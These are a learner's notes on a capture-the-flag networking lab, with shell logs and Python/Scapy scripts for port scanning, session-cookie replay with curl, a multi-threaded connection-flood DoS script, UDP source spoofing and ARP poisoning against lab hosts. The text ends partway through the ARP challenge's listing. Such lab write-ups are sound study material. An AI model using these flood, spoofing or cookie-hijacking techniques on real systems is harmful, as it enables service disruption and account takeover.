
##### Ethernet Video
Covers some of what I have learned on Cisco Networking Basics. Which is great!

##### Internet Protocol
At the ethernet level, we talk using the MAC Address.
ff:ff:ff:ff:ff:ff is broadcast.

IP layer means routing. 
We learned about the packet structure.

##### TCP
The structure of a TCP packet. I am not sure if I need to memorize it or just understand and get familiarized with it.

##### ARP
Same

##### Connect
```
hacker@intercepting-communication~connect:~$ /challenge/
bash: /challenge/: Is a directory
hacker@intercepting-communication~connect:~$ /challenge
bash: /challenge: Is a directory
hacker@intercepting-communication~connect:~$ ls /challenge/
DESCRIPTION.md  run
hacker@intercepting-communication~connect:~$ /challenge/run 
root@ip-10-0-0-1:~# nc 10.0.0.2 31337
```

##### Send
```
hacker@intercepting-communication~send:~$ /challenge/run
root@ip-10-0-0-1:~# nc 10.0.0.2 31337
Hello, World!
```

##### Shutdown
```
hacker@intercepting-communication~shutdown:~$ /challenge/run 
root@ip-10-0-0-1:~# nc 10.0.0.2 31337
^C
root@ip-10-0-0-1:~# man nc
root@ip-10-0-0-1:~# nc -N 10.0.0.2 31337
```

##### Listen
It's important to know how to listen :)
```
hacker@intercepting-communication~listen:~$ /challenge/run 
root@ip-10-0-0-1:~# man nc
root@ip-10-0-0-1:~# nc -l 10.0.0.2 31337
nc: Cannot assign requested address
root@ip-10-0-0-1:~# nc -l 31337
```

##### Scan 1
```
root@ip-10-0-0-1:~/Intro_To_Cybersecurity# ls
Intercepting_Communication  Web_Security
root@ip-10-0-0-1:~/Intro_To_Cybersecurity# cd Intercepting_Communication/
root@ip-10-0-0-1:~/Intro_To_Cybersecurity/Intercepting_Communication# chmod +x Scan_1.sh 
root@ip-10-0-0-1:~/Intro_To_Cybersecurity/Intercepting_Communication# ./Scan_1.sh 
Host 10.0.0.1 is UP
Host 10.0.0.86 is UP
root@ip-10-0-0-1:~/Intro_To_Cybersecurity/Intercepting_Communication# nc 10.0.0.86 31337

root@ip-10-0-0-1:~/Intro_To_Cybersecurity/Intercepting_Communication# cat ./Scan_1.sh 
for i in {1..254}; do
  ping -c 1 -W 1 10.0.0.$i > /dev/null 2>&1 && echo "Host 10.0.0.$i is UP" &
done
wait
```

##### Scan 2
We can use nmap!
```
nmap -n -p 31337 -T5 --max-rtt-timeout 1s --min-parallelism 100 10.0.0.0/16

```
According to Stack Overflow, should be fasty :p
```
nmap -n -Pn -p 31337 --min-rate 2000 --max-rtt-timeout 200ms 10.0.0.0/16
```
Switched to this. too slow.
```
root@ip-10-0-0-1:~# nmap -n -Pn -p 31337 --min-rate 2000 --max-rtt-timeout 200ms 10.0.0.0/16
Starting Nmap 7.99 ( https://nmap.org ) at 2026-10-25 14:51 +0000
Nmap scan report for 10.0.0.1
Host is up.

PORT      STATE    SERVICE
31337/tcp filtered Elite

Nmap scan report for 10.0.92.67
Host is up (0.000044s latency).

PORT      STATE SERVICE
31337/tcp open  Elite
MAC Address: B2:18:33:0D:C7:65 (Unknown)

Nmap done: 65536 IP addresses (2 hosts up) scanned in 74.71 seconds
root@ip-10-0-0-1:~# nc 10.0.92.67 31337
```

##### Monitor 1
Right Click on a packet, Follow, TCP Stream

##### Monitor 2
I got A partial flag after waiting a bit.
It's enough for solving.

##### Sniffing Cookies
In wire shark I captured:
```
GET /ping HTTP/1.1
Host: 10.0.0.2
User-Agent: python-requests/2.32.4
Accept-Encoding: gzip, deflate, zstd
Accept: */*
Connection: keep-alive
Cookie: session=eyJ1c2VyIjoiYWRtaW4ifQ.auCFdA.FTyL9tkw8aU0ydLs2V5iaAzNx5A


HTTP/1.1 200 OK
Server: Werkzeug/3.0.6 Python/3.8.10
Date: Tue, 27 Oct 2026 11:05:34 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 4
Connection: close

pong
```

Ok! lets send a GET request to 10.0.0.2:80 with that cookie!
```
curl -X GET -b "session=eyJ1c2VyIjoiYWRtaW4ifQ.auCFdA.FTyL9tkw8aU0ydLs2V5iaAzNx5A" http://10.0.0.2:80/flag
```

I have to use the same window in the challenge, so only one terminal window. Meh.

##### Network Configuration
```
hacker@intercepting-communication~network-configuration:~$ cat /challenge/run 
#!/usr/bin/exec-suid --real -- /usr/local/bin/python -I

import os
import socket
import time

import psutil
from dojjail import Host, Network

flag = open("/flag").read()
parent_process = psutil.Process(os.getppid())

class ClientHost(Host):
    def entrypoint(self):
        while True:
            time.sleep(1)
            try:
                client_socket = socket.socket()
                client_socket.connect(("10.0.0.3", 31337))
                client_socket.sendall(flag.encode())
                client_socket.close()
            except (OSError, ConnectionError, TimeoutError):
                continue

user_host = Host("ip-10-0-0-1", privileged_uid=parent_process.uids().effective)
client_host = ClientHost("ip-10-0-0-2")
network = Network(hosts={user_host: "10.0.0.1", client_host: "10.0.0.2"}, subnet="10.0.0.0/24")
network.run()

user_host.interactive(environ=parent_process.environ())
```

So i am 10.0.0.1 but 10.0.0.2 sends the flag to 10.0.0.3.
Should I try to change my ip?
The challenge send ARP requests:
"1	0.000000000	da:13:e6:36:62:27	Broadcast	ARP	42	Who has 10.0.0.3? Tell 10.0.0.2"
I want to act as 10.0.0.3 to get the flag.

```
ip addr add 10.0.0.3/24 dev eth0

nc -lvp 31337

```

##### Firewall 1
*"Your host at 10.0.0.1 is receiving traffic on port `31337`; block that traffic."*
```
hacker@intercepting-communication~firewall-1:~$ cat /challenge/run 
#!/usr/bin/exec-suid --real -- /usr/local/bin/python -I

import multiprocessing
import os
import socket
import socketserver
import time

import psutil
from dojjail import Host, Network

flag = open("/flag").read()
parent_process = psutil.Process(os.getppid())

class ServerHost(Host):
    def entrypoint(self):
        last_connected_time = multiprocessing.Value("d", time.time())

        def watchdog():
            while True:
                with last_connected_time.get_lock():
                    if time.time() - last_connected_time.value > 2:
                        print(flag, flush=True)
                        break
                time.sleep(1)

        watchdog_process = multiprocessing.Process(target=watchdog)
        watchdog_process.daemon = True
        watchdog_process.start()

        class ForkingTCPHandler(socketserver.BaseRequestHandler):
            def handle(self):
                with last_connected_time.get_lock():
                    last_connected_time.value = time.time()
                self.request.recv(1024)

        with socketserver.ForkingTCPServer(("0.0.0.0", 31337), ForkingTCPHandler) as server:
            server.serve_forever()

class ClientHost(Host):
    def entrypoint(self):
        while True:
            time.sleep(1)
            try:
                with socket.create_connection(("10.0.0.1", 31337)) as client_socket:
                    client_socket.sendall(b"Hello, World!\n")
            except (OSError, ConnectionError, TimeoutError):
                continue

user_host = ServerHost("ip-10-0-0-1", privileged_uid=parent_process.uids().effective)
client_host = ClientHost("ip-10-0-0-2")
network = Network(hosts={user_host: "10.0.0.1", client_host: "10.0.0.2"}, subnet="10.0.0.0/24")
network.run()

user_host.interactive(environ=parent_process.environ())

```
After a quick Google search I came with this:

```
iptables -A INPUT -p tcp --dport 31337 -j DROP

```

##### Firewall 2
use the -s option
```
iptables -A INPUT -p tcp -s 10.0.0.3 --dport 31337 -j DROP

```

##### Firewall 3
```
iptables -A INPUT -p tcp --dport 31337 -j ACCEPT
```
I looked it up on Google but I should have tried first...

It was wrong! and I knew it. I deleted the firewall rule.
```
root@ip-10-0-0-1:~# iptables -L -v -n --line-numbers
Chain INPUT (policy ACCEPT 0 packets, 0 bytes)
num   pkts bytes target     prot opt in     out     source               destination         
1        0     0 ACCEPT     tcp  --  *      *       0.0.0.0/0            0.0.0.0/0            tcp dpt:31337

Chain FORWARD (policy ACCEPT 0 packets, 0 bytes)
num   pkts bytes target     prot opt in     out     source               destination         

Chain OUTPUT (policy ACCEPT 0 packets, 0 bytes)
num   pkts bytes target     prot opt in     out     source               destination         
1        0     0 DROP       tcp  --  *      *       0.0.0.0/0            0.0.0.0/0            tcp dpt:31337
2        0     0 ACCEPT     tcp  --  *      *       0.0.0.0/0            0.0.0.0/0            tcp dpt:31337
root@ip-10-0-0-1:~# iptables -D OUTPUT 1 
root@ip-10-0-0-1:~# iptables -L -v -n --line-numbers
Chain INPUT (policy ACCEPT 0 packets, 0 bytes)
num   pkts bytes target     prot opt in     out     source               destination         
1        0     0 ACCEPT     tcp  --  *      *       0.0.0.0/0            0.0.0.0/0            tcp dpt:31337

Chain FORWARD (policy ACCEPT 0 packets, 0 bytes)
num   pkts bytes target     prot opt in     out     source               destination         

Chain OUTPUT (policy ACCEPT 0 packets, 0 bytes)
num   pkts bytes target     prot opt in     out     source               destination         
1        0     0 ACCEPT     tcp  --  *      *       0.0.0.0/0            0.0.0.0/0            tcp dpt:31337

root@ip-10-0-0-1:~# nc -nv 10.0.0.2 31337
Connection to 10.0.0.2 31337 port [tcp/*] succeeded!
```

The first lines are garbage. I found out I needed to delete the rule mid-way.

##### DOS 1
```
hacker@intercepting-communication~denial-of-service-1:~$ cat /challenge/run 
#!/usr/bin/exec-suid --real -- /usr/local/bin/python -I

import os
import socket
import time

import psutil
from dojjail import Host, Network
from dojjail.capabilities import limit_capabilities

flag = open("/flag").read()
parent_process = psutil.Process(os.getppid())

class ServerHost(Host):
    def entrypoint(self):
        server_socket = socket.socket()
        server_socket.bind(("0.0.0.0", 31337))
        server_socket.listen(1)
        while True:
            try:
                connection, _ = server_socket.accept()
                connection.recv(1024)
                connection.close()
            except ConnectionError:
                continue

class ClientHost(Host):
    def entrypoint(self):
        while True:
            time.sleep(1)
            try:
                with socket.create_connection(("10.0.0.2", 31337), timeout=1) as client_socket:
                    client_socket.sendall(b"Hello, World!\n")
            except (TimeoutError, socket.timeout):
                print(flag, flush=True)
                break
            except (OSError, ConnectionError):
                continue

user_host = Host("ip-10-0-0-1", privileged_uid=parent_process.uids().effective)
server_host = ServerHost("ip-10-0-0-2")
client_host = ClientHost("ip-10-0-0-3")
network = Network(hosts={user_host: "10.0.0.1", server_host: "10.0.0.2", client_host: "10.0.0.3"},
                  subnet="10.0.0.0/24")
network.run()

user_host.interactive(preexec_fn=lambda: limit_capabilities(0), environ=parent_process.environ())
```

I will use my local qwen3.6 for how to DOS. 
It did not do anything meaningful...

```
#!/usr/bin/env python3
import socket

import threading

import time

import sys

  

TARGET_IP = "10.0.0.2"

TARGET_PORT = 31337

THREADS = 50

DURATION = 30

  

# Use an Event to signal threads to stop

stop_event = threading.Event()

  

def flood_worker():

    # In a real SYN flood, you would use Scapy or raw sockets here.

    # For this example, we'll just create a socket to simulate load.

    while not stop_event.is_set():

        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

        try:

            # This does NOT send a SYN. It's just a placeholder.

            # The real attack logic goes here.

            sock.settimeout(0.1)

            sock.connect((TARGET_IP, TARGET_PORT)) # This initiates a SYN

        except Exception:

            pass

        finally:

            sock.close()

  

if __name__ == "__main__":

    print(f"Starting flood on {TARGET_IP}:{TARGET_PORT} for {DURATION} seconds...")

    threads = []

    for i in range(THREADS):

        t = threading.Thread(target=flood_worker)

        t.daemon = True  # Key: Daemon threads die when the main thread exits

        t.start()

        threads.append(t)

  

    try:

        time.sleep(DURATION)

    except KeyboardInterrupt:

        print("\nInterrupt received, stopping threads...")

    finally:

        # Signal all threads to stop

        stop_event.set()

        # Give them a moment to finish gracefully

        for t in threads:

            t.join(timeout=1.0)

        print("All threads stopped. Exiting.")
```

##### DOS 2 
works as well

##### DOS 3
```
#!/usr/bin/env python3

import os, sys, socket, threading, time, random, resource

from multiprocessing import Process, Manager

  

TARGET_IP   = "10.0.0.2"

TARGET_PORT = 31337

WORKERS     = 6

THREADS     = 400

DURATION    = 180

SOURCE_IPS  = []        # leave [] unless you added IPs to eth0

CONNECT_TO  = 2.0

  

def bump_fd_limit():

    try:

        soft, hard = resource.getrlimit(resource.RLIMIT_NOFILE)

        want = 65535 if hard == resource.RLIM_INFINITY else min(hard, 65535)

        resource.setrlimit(resource.RLIMIT_NOFILE, (want, hard))

    except Exception:

        pass

  

def one_attempt(stats, lock, stop_evt):

    if stop_evt.is_set():

        return

    try:

        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

        s.settimeout(CONNECT_TO)

        if SOURCE_IPS:

            try: s.bind((random.choice(SOURCE_IPS), 0))

            except OSError: pass

        s.connect((TARGET_IP, TARGET_PORT))

    except Exception:

        with lock:

            stats['refused'] = stats.get('refused', 0) + 1

        return

    try:

        s.recv(1)

        with lock:

            stats['ok'] = stats.get('ok', 0) + 1

    except socket.timeout:

        with lock:

            stats['timeout'] = stats.get('timeout', 0) + 1

    except Exception:

        with lock:

            stats['ok'] = stats.get('ok', 0) + 1

    finally:

        try: s.close()

        except Exception: pass

  

def worker_proc(stats, lock, stop_evt, duration):

    def t():

        while not stop_evt.is_set():

            one_attempt(stats, lock, stop_evt)

    ts = [threading.Thread(target=t, daemon=True) for _ in range(THREADS)]

    for th in ts: th.start()

    time.sleep(duration)

    stop_evt.set()

  

def baseline_test():

    print("[*] BASELINE — probing target before flood (this is 'normal'):")

    for i in range(2):

        try:

            s = socket.socket(); s.settimeout(5.0)

            t0 = time.time()

            s.connect((TARGET_IP, TARGET_PORT))

            print(f"    connect OK in {(time.time()-t0)*1000:.0f}ms")

            t1 = time.time()

            try:

                data = s.recv(512)

                print(f"    recv {len(data)} bytes after {(time.time()-t1)*1000:.0f}ms: {data[:200]!r}")

            except socket.timeout:

                print(f"    recv TIMEOUT after 5s — server sends NOTHING on connect")

            s.close()

        except Exception as e:

            print(f"    connect FAILED: {e}")

        time.sleep(0.5)

    print()

  

def main():

    bump_fd_limit()

    print(f"[*] Target {TARGET_IP}:{TARGET_PORT}")

    baseline_test()

  

    print(f"[*] Flooding: {WORKERS} procs x {THREADS} threads, {DURATION}s")

    print(f"[*] Open a 2nd terminal now and probe the target continuously.\n")

    with Manager() as mgr:

        stats = mgr.dict(); stats['ok']=0; stats['timeout']=0; stats['refused']=0

        lock = mgr.Lock(); stop_evt = mgr.Event()

        procs = [Process(target=worker_proc, args=(stats, lock, stop_evt, DURATION)) for _ in range(WORKERS)]

        for p in procs: p.start()

        try:

            t0 = time.time()

            while any(p.is_alive() for p in procs):

                time.sleep(1)

                el = int(time.time() - t0)

                o, to, r = stats.get('ok',0), stats.get('timeout',0), stats.get('refused',0)

                print(f"t={el:3d}s  ok={o:6d}({o/max(el,1):5.0f}/s)  "

                      f"timeout={to:5d}({to/max(el,1):4.0f}/s)  refused={r:6d}")

        except KeyboardInterrupt:

            print("\n[!] Interrupt")

        finally:

            stop_evt.set()

            for p in procs: p.join(timeout=5)

        print(f"\n[=] Final: {dict(stats)}")

        print("[=] Interpretation:")

        print("    ok/s high, timeout~0     → target forking fine, not saturated")

        print("    timeout/s climbing       → accept() works but fork() fails  ← WIN")

        print("    refused/s climbing       → backlog full or service dead     ← WIN")

  

if __name__ == "__main__":

    main()
```

```
ulimit -n 65535
```

##### Ethernet

```
hacker@intercepting-communication~ethernet:~$ cat /challenge/run 
#!/usr/bin/exec-suid --real -- /usr/local/bin/python -I

import os

import psutil
import scapy.all as scapy
from dojjail import Host, Network

flag = open("/flag").read()
parent_process = psutil.Process(os.getppid())

class RawPacketHost(Host):
    def entrypoint(self):
        scapy.conf.ifaces.reload()
        scapy.sniff(prn=self.handle_packet, iface="eth0")

    def handle_packet(self, packet):
        if "Ether" not in packet:
            return
        if packet["Ether"].type == 0xFFFF:
            print(flag, flush=True)

user_host = Host("ip-10-0-0-1", privileged_uid=parent_process.uids().effective)
raw_packet_host = RawPacketHost("ip-10-0-0-2")
network = Network(hosts={user_host: "10.0.0.1", raw_packet_host: "10.0.0.2"}, subnet="10.0.0.0/24")
network.run()

user_host.interactive(environ=parent_process.environ())
```

So I'll run this command to find the MAC address of 10.0.0.2:
```
root@ip-10-0-0-1:~# ping -c 1 10.0.0.2

root@ip-10-0-0-1:~# arp -n 10.0.0.2
Address                  HWtype  HWaddress           Flags Mask            Iface
10.0.0.2                 ether   0e:02:4e:ee:51:1a   C                     eth0
```

My own:

```
root@ip-10-0-0-1:~# ip link
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN mode DEFAULT group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
3: eth0@if4: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP mode DEFAULT group default qlen 1000
    link/ether 5a:2d:5e:5d:e0:02 brd ff:ff:ff:ff:ff:ff link-netnsid 0
```

Script:
```
import socket
import struct

def send_custom_eth_frame(interface="eth0"):
    # 1. Create a raw socket targeting the link layer (Layer 2)
    # ETH_P_ALL (0x0003) captures/sends all protocols at the link layer
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0003))
    
    # 2. Bind the socket to your specific network interface
    s.bind((interface, 0))
    
    # 3. Define MAC addresses (6 bytes each)
    # Replace these with your actual source and destination MACs
    src_mac = b'\x5a\x2d\x5e\x5d\xe0\x02' 
    dst_mac = b'\x0e\x02\x4e\xee\x51\x1a' # Broadcast address used as an example
    
    # 4. Define the custom EtherType (0xFFFF)
    # Packed as a 2-byte big-endian network short unsigned integer ('!H')
    eth_type = struct.pack('!H', 0xFFFF)
    
    # 5. Define your payload data
    payload = b'Hello from raw socket with EtherType 0xFFFF!'
    
    # 6. Construct the Ethernet frame header (14 bytes total) + Payload
    # Order: Destination MAC (6B) + Source MAC (6B) + EtherType (2B) + Payload
    packet = dst_mac + src_mac + eth_type + payload
    
    # 7. Send the packet
    bytes_sent = s.send(packet)
    print(f"Successfully sent {bytes_sent} bytes on {interface} with EtherType 0xFFFF.")
    
    s.close()

if __name__ == "__main__":
    # Change "eth0" to your target interface name (e.g., "eth0", "wlan0", "en0")
    send_custom_eth_frame(interface="eth0")

```

##### IP
Lets try to send an IP packet, reconstructing the previous script.
Worst case scenario I'll get it wrong IG :)

Source IP is 10.0.0.2, DEST is 10.0.0.2

I will use Scapy because native socket sucks.

```
from scapy.all import IP, Raw, send

  

packet = IP(dst="10.0.0.2", proto=0xFF) / Raw(load="TestData")

  

packet.show()

  

send(packet)
```

##### TCP
```
from scapy.all import IP, TCP, send

  

ip_layer = IP(dst="10.0.0.2")

tcp_layer = TCP(sport=31337, dport=31337, seq=31337, ack=31337, flags="APRSF")

  

# 2. Combine layers

packet = ip_layer / tcp_layer

  

send(packet)
```

##### TCP Handshake
I should watch a video about all of this. I don't quite grasp TCP.

```
from scapy.all import *

  

ip_layer = IP(dst="10.0.0.2")

udp_layer = UDP(dport=31337)

  

packet = ip_layer / udp_layer/Raw(load="Hello, World!\n")

  

send(packet)
```
So far, not working.

```
root@ip-10-0-0-1:~/Intro_To_Cybersecurity/Intercepting_Communication# cat /challenge/run 
#!/usr/bin/exec-suid --real -- /usr/local/bin/python -I

import psutil
import socket
import os

from dojjail import Host, Network

flag = open("/flag").read()
parent_process = psutil.Process(os.getppid())

class ServerHost(Host):
    def entrypoint(self):
        server_socket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        server_socket.bind(("0.0.0.0", 31337))
        while True:
            try:
                client_message, (client_host, client_port) = server_socket.recvfrom(1024)
                if client_message == b"Hello, World!\n":
                    server_socket.sendto(flag.encode(), (client_host, client_port))
            except ConnectionError:
                continue

user_host = Host("ip-10-0-0-1", privileged_uid=parent_process.uids().effective)
server_host = ServerHost("ip-10-0-0-2")
network = Network(hosts={user_host: "10.0.0.1", server_host: "10.0.0.2"}, subnet="10.0.0.0/24")
network.run()

```
I dont see it in wireshark.

```
from scapy.all import *

  

ip_layer = IP(dst="10.0.0.2")

udp_layer = UDP(sport=31337, dport=31337)

  

packet = ip_layer / udp_layer/Raw(load="Hello, World!\n")

  

reply = sr1(packet, timeout=3, verbose=0)

if reply and Raw in reply:

    print(reply[Raw].load.decode())
```
I added the sport and send&reply.

##### UDP 2
```
hacker@intercepting-communication~udp-2:~$ cat /challenge/run 
#!/usr/bin/exec-suid --real -- /usr/local/bin/python -I

import psutil
import socket
import os

from dojjail import Host, Network

flag = open("/flag").read()
parent_process = psutil.Process(os.getppid())

class ServerHost(Host):
    def entrypoint(self):
        server_socket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        server_socket.bind(("0.0.0.0", 31337))
        while True:
            try:
                client_message, (client_host, client_port) = server_socket.recvfrom(1024)
                if client_port == 31338 and client_message == b"Hello, World!\n":
                    server_socket.sendto(flag.encode(), (client_host, client_port))
            except ConnectionError:
                continue

user_host = Host("ip-10-0-0-1", privileged_uid=parent_process.uids().effective)
server_host = ServerHost("ip-10-0-0-2")
network = Network(hosts={user_host: "10.0.0.1", server_host: "10.0.0.2"}, subnet="10.0.0.0/24")
network.run()

user_host.interactive(environ=parent_process.environ())
```

```
from scapy.all import *

  

ip_layer = IP(dst="10.0.0.2")

udp_layer = UDP(sport=31338, dport=31337)

  

packet = ip_layer / udp_layer/Raw(load="Hello, World!\n")

  

reply = sr1(packet, timeout=3, verbose=0)

if reply and Raw in reply:

    print(reply[Raw].load.decode())
```

##### UDP Spoofing 1
```
hacker@intercepting-communication~udp-spoofing-1:~$ cat /challenge/run 
#!/usr/bin/exec-suid --real -- /usr/local/bin/python -I

import psutil
import socket
import time
import os

from dojjail import Host, Network

flag = open("/flag").read()
parent_process = psutil.Process(os.getppid())

class ServerHost(Host):
    def entrypoint(self):
        server_socket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        server_socket.bind(("0.0.0.0", 31337))
        while True:
            try:
                client_message, (client_host, client_port) = server_socket.recvfrom(1024)
                if client_message.strip() == b"ACTION?":
                    server_socket.sendto(b"NONE", (client_host, client_port))
            except ConnectionError:
                continue

class ClientHost(Host):
    def entrypoint(self):
        client_socket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        client_socket.bind(("0.0.0.0", 31338))
        while True:
            try:
                client_socket.sendto(b"ACTION?", ("10.0.0.3", 31337))
                message, (peer_host, peer_port) = client_socket.recvfrom(1024)
                if peer_port == 31337 and message.strip() == b"FLAG":
                    print(f"YOUR FLAG: {flag}")

                time.sleep(1)
            except ConnectionError:
                continue

user_host = Host("ip-10-0-0-1", privileged_uid=parent_process.uids().effective)
client_host = ClientHost("ip-10-0-0-2")
server_host = ServerHost("ip-10-0-0-3")
network = Network(hosts={user_host: "10.0.0.1", client_host: "10.0.0.2", server_host: "10.0.0.3"}, subnet="10.0.0.0/24")
network.run()

user_host.interactive(environ=parent_process.environ())
```
I should talk to 10.0.0.3 as 10.0.0.2?
```
client_socket.sendto(b"ACTION?", ("10.0.0.3", 31337))
```
What does 'ACTION?' mean?
So I think I need to fabricate a packet from the server to the client.
YES!
I sent a packet from the server @ 10.0.0.3:31337 to the client @ 10.0.0.2:31338 with the message as "FLAG".
```
from scapy.all import *

  

ip_layer = IP(dst="10.0.0.2", src="10.0.0.3")

udp_layer = UDP(dport=31338, sport=31337)

  

packet = ip_layer / udp_layer/Raw(load=b"FLAG")

  

reply = sr1(packet, timeout=3, verbose=0)

if reply and Raw in reply:

    print(reply[Raw].load.decode())
```

##### UDP Spoofing 2
```
hacker@intercepting-communication~udp-spoofing-2:~$ cat /challenge/run 
#!/usr/bin/exec-suid --real -- /usr/local/bin/python -I

import psutil
import socket
import time
import os

from dojjail import Host, Network

flag = open("/flag").read()
parent_process = psutil.Process(os.getppid())

class ServerHost(Host):
    def entrypoint(self):
        server_socket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        server_socket.bind(("0.0.0.0", 31337))
        while True:
            try:
                client_message, (client_host, client_port) = server_socket.recvfrom(1024)
                if client_message.strip() == b"ACTION?":
                    server_socket.sendto(b"NONE", (client_host, client_port))
            except ConnectionError:
                continue

class ClientHost(Host):
    def entrypoint(self):
        client_socket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        client_socket.bind(("0.0.0.0", 31338))
        while True:
            time.sleep(1)
            try:
                client_socket.sendto(b"ACTION?", ("10.0.0.3", 31337))
                message, (peer_host, peer_port) = client_socket.recvfrom(1024)
                if peer_port == 31337 and message.startswith(b"FLAG"):
                    _, flag_host, flag_port = message.strip().split(b":")
                    client_socket.sendto(flag.encode(), (flag_host, int(flag_port)))
            except (ConnectionError, ValueError):
                continue

user_host = Host("ip-10-0-0-1", privileged_uid=parent_process.uids().effective)
client_host = ClientHost("ip-10-0-0-2")
server_host = ServerHost("ip-10-0-0-3")
network = Network(hosts={user_host: "10.0.0.1", client_host: "10.0.0.2", server_host: "10.0.0.3"}, subnet="10.0.0.0/24")
network.run()

user_host.interactive(environ=parent_process.environ())
```

Server: 10.0.0.3:31337
Client: 10.0.0.2:31338
Lets try sniffing around with wireshark.
Nothing on wireshark. Because I needed to include the ip and the port I want to send to!
And I need to spam?
2.11.26
Apperantly I forgot to add dates and timestamps for a long time.
So the client ask the server for ACTION? and the server send back NONE.
If the client gets back FLAG then it send the flag to the address that was sent to him.
It checks the response every second. So I do need to spam.
The payload should be:
FLAG:10.0.0.1:6969

I cant even get the flag with LLM help. It's not showing on the listener. I have no clue wtf is going on.
Finally! The problem was that I ran the vnet on two different terminals and it set up two networks. Bleh.
Script:
```
import threading, time

from scapy.all import send, sniff, IP, UDP, Raw

  

# send() resolves the victim's MAC via ARP automatically —

# no hardcoded MACs, works across fresh dojjail instances.

pkt = (

    IP(src="10.0.0.3", dst="10.0.0.2")

    / UDP(sport=31337, dport=31338)

    / Raw(load=b"FLAG:10.0.0.1:6969")

)

  

def spam():

    send(pkt, loop=1, inter=0.001, verbose=0)

  

def listen():

    def handle(p):

        if Raw in p:

            print("[FLAG]", p[Raw].load.decode(errors="replace").strip(), flush=True)

    # sniff() reads at AF_PACKET level, bypassing the bad-checksum drop

    sniff(iface="eth0", filter="udp and dst port 6969", prn=handle, store=0)

  

threading.Thread(target=listen, daemon=True).start()

threading.Thread(target=spam, daemon=True).start()

time.sleep(30)
```

So either I'll use threads or just run two files with &.

##### UDP Spoofing 3
Server:
```
hacker@intercepting-communication~udp-spoofing-3:~$ cat /challenge/run 
#!/usr/bin/exec-suid --real -- /usr/local/bin/python -I

import psutil
import socket
import time
import os

from dojjail import Host, Network

flag = open("/flag").read()
parent_process = psutil.Process(os.getppid())

class ServerHost(Host):
    def entrypoint(self):
        server_socket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        server_socket.bind(("0.0.0.0", 31337))
        while True:
            try:
                client_message, (client_host, client_port) = server_socket.recvfrom(1024)
                if client_message.strip() == b"ACTION?":
                    server_socket.sendto(b"NONE", (client_host, client_port))
            except ConnectionError:
                continue

class ClientHost(Host):
    def entrypoint(self):
        client_socket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        while True:
            time.sleep(1)
            try:
                client_socket.sendto(b"ACTION?", ("10.0.0.3", 31337))
                message, (peer_host, peer_port) = client_socket.recvfrom(1024)
                if peer_port == 31337 and message.startswith(b"FLAG"):
                    _, flag_host, flag_port = message.strip().split(b":")
                    client_socket.sendto(flag.encode(), (flag_host, int(flag_port)))
            except (ConnectionError, ValueError):
                continue

user_host = Host("ip-10-0-0-1", privileged_uid=parent_process.uids().effective)
client_host = ClientHost("ip-10-0-0-2")
server_host = ServerHost("ip-10-0-0-3")
network = Network(hosts={user_host: "10.0.0.1", client_host: "10.0.0.2", server_host: "10.0.0.3"}, subnet="10.0.0.0/24")
network.run()

user_host.interactive(environ=parent_process.environ())
```


This time the destination port is randomized. Lets Brute-Force!!!!!!
Well, wrong technique. and very slow.

ARP Poisoning?
Man, I am learning nothing here. I don't get this subject. My brain feels drained. And the LLM did all the work!
Ok. I did ARP poisoning and made the client think that I am 10.0.0.3, that my MAC address is that of 10.0.0.3
10.0.0.2 sent me ACTION? with his dport. Then I can send him the old payload and get the flag.
But what would happen if 10.0.0.2 already had the MAC address of 10.0.0.3?
Well, it can't. Apperantly.
I don't like networking.

##### UDP Spoofing 4
```
hacker@intercepting-communication~udp-spoofing-4:~$ cat /challenge/run 
#!/usr/bin/exec-suid --real -- /usr/local/bin/python -I

import psutil
import socket
import time
import os

from dojjail import Host, Network

flag = open("/flag").read()
parent_process = psutil.Process(os.getppid())

class ServerHost(Host):
    def entrypoint(self):
        server_socket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        server_socket.bind(("0.0.0.0", 31337))
        while True:
            try:
                client_message, (client_host, client_port) = server_socket.recvfrom(1024)
                if client_message.strip() == b"ACTION?":
                    server_socket.sendto(b"NONE", (client_host, client_port))
            except ConnectionError:
                continue

class ClientHost(Host):
    def entrypoint(self):
        client_socket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        while True:
            time.sleep(1)
            try:
                client_socket.sendto(b"ACTION?", ("10.0.0.3", 31337))
                message, (peer_host, peer_port) = client_socket.recvfrom(1024)
                if peer_host == "10.0.0.3" and peer_port == 31337 and message.startswith(b"FLAG"):
                    _, flag_host, flag_port = message.strip().split(b":")
                    client_socket.sendto(flag.encode(), (flag_host, int(flag_port)))
            except (ConnectionError, ValueError):
                continue

user_host = Host("ip-10-0-0-1", privileged_uid=parent_process.uids().effective)
client_host = ClientHost("ip-10-0-0-2")
server_host = ServerHost("ip-10-0-0-3")
network = Network(hosts={user_host: "10.0.0.1", client_host: "10.0.0.2", server_host: "10.0.0.3"}, subnet="10.0.0.0/24")
network.run()

user_host.interactive(environ=parent_process.environ())
```

Very simple. Just change the MY_IP to SERVER_IP when sending the packet.

##### ARP
```
root@ip-10-0-0-1:~# cat /challenge/run 
#!/usr/bin/exec-suid --real -- /usr/local/bin/python -I

import os

import psutil
import scapy.all as scapy
from dojjail import Host, Network

WHO_HAS = 1
IS_AT = 2

flag = open("/flag").read()
parent_process = psutil.Process(os.getppid())

class RawPacketHost(Host):
    def entrypoint(self):
        scapy.conf.ifaces.reload()
        scapy.sniff(prn=self.handle_packet, iface="eth0")

    def handle_packet(self, packet):
        if "ARP" not in packet:
            return
        if (packet["ARP"].psrc == "10.0.0.42" and packet["ARP"].hwsrc == "42:42:42:42:42:42" and
            packet["ARP"].op == IS_AT):
            print(flag, flush=True)

